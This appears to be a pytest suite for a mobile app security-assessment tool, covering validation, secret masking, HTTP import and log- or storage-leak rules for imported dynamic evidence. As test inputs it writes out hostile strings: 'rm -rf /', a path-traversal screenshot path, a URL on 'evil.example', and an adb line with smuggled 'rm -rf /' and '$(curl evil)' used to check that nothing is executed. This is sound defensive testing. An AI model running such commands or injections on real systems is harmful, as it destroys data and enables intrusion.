"""Phase 5/6: dynamic evidence import (validation, sanitisation, storage) and evidence rules."""
import json
import subprocess

import pytest

from app.services.dynamic_evidence import CATEGORIES, EvidenceImportError, parse_document, to_records
from tests.helpers import by_rule, candidates, findings, run_rule, run_static, setup_assessment


def item(**over):
    base = {"timestamp": "2026-10-08T10:15:00Z", "source_tool": "logcat", "category": "logcat",
            "event_type": "log_line", "class": "com.lab.app.LoginActivity", "method": "onLogin",
            "data": "D/Login: user=alice@example.org password=hunter2"}
    base.update(over)
    return base


def doc(*items, **top):
    return json.dumps({"schema_version": "1.0", "evidence": list(items), **top})


# ---- validation -----------------------------------------------------------------
def test_all_categories_accepted():
    items = parse_document(doc(*[item(category=c) for c in CATEGORIES]))
    assert [i.category for i in items] == list(CATEGORIES)


def test_bare_list_and_document_level_tool():
    items = parse_document(json.dumps([{k: v for k, v in item().items() if k != "source_tool"}]).replace(
        "[{", '{"source_tool": "frida", "evidence": [{', 1).rstrip("]") + "]}")
    assert items[0].source_tool == "frida"
    assert parse_document(json.dumps([item()]))[0].category == "logcat"


@pytest.mark.parametrize("raw,message", [
    ("", "empty"),
    ("{not json", "Malformed JSON"),
    ("42", "must be an object"),
    (doc(), "evidence"),
    (doc(item(category="keylogger")), "category"),
    (doc(item(timestamp="yesterday")), "timestamp"),
    (doc(item(data="")), "data"),
    (doc(item(command="rm -rf /")), "command"),
    (doc(item(screenshot="../../etc/passwd.png")), "screenshot"),
    (doc(item(screenshot="https://evil.example/x.png")), "screenshot"),
    (doc(item(finding_id=-1)), "finding_id"),
    (doc(item(rule_id="not a rule id")), "rule_id"),
    (json.dumps({"schema_version": "2.0", "evidence": [item()]}), "schema_version"),
    (doc(item(data="x" * 20_001)), "data"),
])
def test_malformed_evidence_rejected(raw, message):
    with pytest.raises(EvidenceImportError, match=message):
        parse_document(raw)


def test_oversized_document_rejected():
    with pytest.raises(EvidenceImportError, match="2 MB"):
        parse_document(b"[" + b" " * (2 * 1024 * 1024 + 10) + b"]")


def test_values_are_masked_on_import():
    (rec,) = to_records(parse_document(doc(item())))
    assert "hunter2" not in rec["data"] and "alice@example.org" not in rec["data"]
    assert {r["kind"] for r in rec["redactions"]} == {"password", "email"}


# ---- HTTP import --------------------------------------------------------------
def test_import_and_list(client):
    pid, _ = setup_assessment(client)
    r = client.post(f"/projects/{pid}/dynamic-evidence", data={"json_text": doc(item(), item(category="sqlite",
                    data="users table row: token=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.c2lnbmF0dXJlMTIz"))},
                    headers={"accept": "application/json"})
    assert r.status_code == 200 and r.json()["imported"] == 2
    stored = client.get(f"/projects/{pid}/dynamic-evidence").json()["evidence"]
    assert len(stored) == 2 and all("hunter2" not in e["data"] and "eyJhbGciOi" not in e["data"] for e in stored)
    assert "LoginActivity" in client.get(f"/projects/{pid}/evidence").text


def test_import_via_file_upload(client):
    pid, _ = setup_assessment(client)
    r = client.post(f"/projects/{pid}/dynamic-evidence", files={"file": ("ev.json", doc(item()), "application/json")})
    assert r.status_code == 200 and "Imported 1 observation" in r.text


@pytest.mark.parametrize("payload", [{"json_text": "{broken"}, {"json_text": doc(item(category="nope"))}, {}])
def test_malformed_import_does_not_crash_or_store(client, payload):
    pid, _ = setup_assessment(client)
    r = client.post(f"/projects/{pid}/dynamic-evidence", data=payload)
    assert r.status_code == 400 and 'class="error"' in r.text
    assert client.get(f"/projects/{pid}/dynamic-evidence").json()["evidence"] == []


def test_import_is_all_or_nothing(client):
    pid, _ = setup_assessment(client)
    r = client.post(f"/projects/{pid}/dynamic-evidence", data={"json_text": doc(item(), item(finding_id=999))})
    assert r.status_code == 400 and "not a finding of this assessment" in r.text
    assert client.get(f"/projects/{pid}/dynamic-evidence").json()["evidence"] == []


def test_unknown_rule_reference_rejected(client):
    pid, _ = setup_assessment(client)
    r = client.post(f"/projects/{pid}/dynamic-evidence", data={"json_text": doc(item(rule_id="MADE_UP"))})
    assert r.status_code == 400 and "not a registered rule" in r.text


def test_imported_commands_are_never_executed(client, monkeypatch):
    def boom(*a, **k):
        raise AssertionError("a process was launched")
    for name in ("Popen", "run", "call", "check_output"):
        monkeypatch.setattr(subprocess, name, boom)
    pid, _ = setup_assessment(client)
    payload = doc(item(data="adb shell pm install /sdcard/x.apk; rm -rf / ; $(curl evil)"))
    r = client.post(f"/projects/{pid}/dynamic-evidence", data={"json_text": payload})
    assert r.status_code == 200
    (stored,) = client.get(f"/projects/{pid}/dynamic-evidence").json()["evidence"]
    assert "pm install" in stored["data"]  # stored as inert text


def test_evidence_can_reference_a_candidate_finding(client):
    pid, _ = setup_assessment(client)
    run_static(client, pid)
    fid = findings(client, pid)[0]["id"]
    r = client.post(f"/projects/{pid}/dynamic-evidence", data={"json_text": doc(item(finding_id=fid))})
    assert r.status_code == 200
    detail = client.get(f"/projects/{pid}/findings/{fid}/json").json()
    assert any(e["kind"] == "dynamic" and e["dynamic_evidence_id"] for e in detail["evidence"])
    assert detail["status"] == "candidate"  # linking evidence never verifies


# ---- Phase 6 rules on imported evidence ----------------------------------------------
def dyn(id_, category="logcat", data="", cls="com.lab.app.LoginActivity"):
    (rec,) = to_records(parse_document(doc(item(category=category, data=data, **{"class": cls}))))
    rec.update(id=id_, class_name=rec["class_name"])
    return rec


def test_log_rule_true_positive_password_and_token():
    evs = [dyn(1, data="D/Login: password=hunter2"), dyn(2, data="D/Api: Authorization: Bearer abcdefghijklmnopqrstuvwxyz123456")]
    (f,) = candidates("SENSITIVE_DATA_IN_LOGS", dynamic=evs)
    assert f.confidence == "high" and f.severity == "medium" and f.status == "candidate"
    assert "password" in f.title and len(f.evidence) == 2 and f.evidence[0].dynamic_evidence_id == 1
    assert "hunter2" not in json.dumps([e.data for e in f.evidence])


def test_log_rule_ignores_keywords_without_values():
    evs = [dyn(1, data="I/Auth: password field focused"), dyn(2, data="D/Session: token refresh started"),
           dyn(3, data="D/Login: password=null")]
    found, suppressed = run_rule("SENSITIVE_DATA_IN_LOGS", dynamic=evs)
    assert found == [] and len(suppressed) == 3


def test_log_rule_account_data_is_lower_confidence():
    (f,) = candidates("SENSITIVE_DATA_IN_LOGS", dynamic=[dyn(1, data="D/Profile: loaded alice@example.org")])
    assert (f.confidence, f.severity) == ("medium", "low")


def test_log_rule_counts_tester_redacted_values():
    (f,) = candidates("SENSITIVE_DATA_IN_LOGS", dynamic=[dyn(1, data="D/Login: password=[REDACTED]")])
    assert f.confidence == "high"


def test_log_rule_groups_by_component():
    evs = [dyn(1, data="password=aa11bb22", cls="com.a.One"), dyn(2, data="password=cc33dd44", cls="com.a.Two"),
           dyn(3, data="token=ee55ff66gg77", cls="com.a.One")]
    found = candidates("SENSITIVE_DATA_IN_LOGS", dynamic=evs)
    assert sorted((f.affected_component, len(f.evidence)) for f in found) == [("com.a.One", 2), ("com.a.Two", 1)]


def test_storage_rule_uses_shared_preferences_mapping():
    (f,) = candidates("SENSITIVE_DATA_IN_LOCAL_STORAGE",
                      dynamic=[dyn(1, category="shared_preferences", data='<string name="auth_token">abc123def456ghi</string>'),
                               dyn(2, category="logcat", data="password=hunter2")])
    assert [m.mastg_id for m in f.mappings] == ["MASTG-TEST-0287"]


def test_dynamic_rules_skipped_without_evidence(client):
    pid, _ = setup_assessment(client)
    run_static(client, pid)
    run = client.get(f"/projects/{pid}/rule-runs/latest").json()["summary"]
    assert "SENSITIVE_DATA_IN_LOGS" in run["skipped"] and "dynamic evidence" in run["skipped"]["SENSITIVE_DATA_IN_LOGS"]


def test_log_finding_created_after_import_and_reevaluation(client):
    pid, _ = setup_assessment(client)
    run_static(client, pid)
    client.post(f"/projects/{pid}/dynamic-evidence", data={"json_text": doc(item())})
    client.post(f"/projects/{pid}/rules/evaluate")
    (f,) = by_rule(findings(client, pid), "SENSITIVE_DATA_IN_LOGS")
    assert f["status"] == "candidate"
    ev = client.get(f"/projects/{pid}/dynamic-evidence").json()["evidence"][0]
    assert ev["finding_id"] == f["id"]
